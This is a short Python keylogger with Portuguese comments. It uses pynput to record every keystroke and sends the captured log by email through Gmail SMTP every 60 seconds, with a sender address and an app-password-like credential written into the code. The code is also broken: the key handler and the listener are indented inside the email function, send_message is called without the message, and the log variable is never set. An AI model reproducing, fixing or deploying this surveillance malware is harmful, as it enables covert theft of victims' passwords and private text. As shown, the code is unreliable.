from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

#Configurações de E-mail
EMAIL_ORIGEM = 'Fulano@beltrano.com'
EMAIL_DESTINO = 'Ciclano@beltrano.com'
SENHA = 'hcdr jtcs lwjy iolw'

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['Subject'] = 'dados capturados do Keylogger'
        msg['From'] = EMAIL_ORIGEM
        msg['To'] = EMAIL_DESTINO

        try:
            server = smtplib.SMTP('smtp.gmail.com', 587)
            server.starttls()
            server.login(EMAIL_ORIGEM, SENHA)
            server.send_message()
        except Exception as e:
            print(f"Erro ao enviar e-mail: {e}") 
        log = ""

        #agendar o envio do e-mail em 60 segundos
        Timer(60, enviar_email).start()

        def on_press(key):
            global log
            try:
                log += key.char
            except AttributeError:
                if key == keyboard.Key.space:
                    log += " "
                elif key == keyboard.Key.enter:
                    log += "\n"
                elif key == keyboard.Key.tab:
                    log += "\t"
                elif key == keyboard.Key.backspace:
                    log += "[BACKSPACE]"
                elif key == keyboard.Key.esc:
                    log += "[ESC]"
                else:
                   pass #ignorar ctrl, shift...

#iniciar o keylogger e envia automaticamente

        with keyboard.Listener(on_press=on_press) as listener:
             enviar_email()
             listener.join()
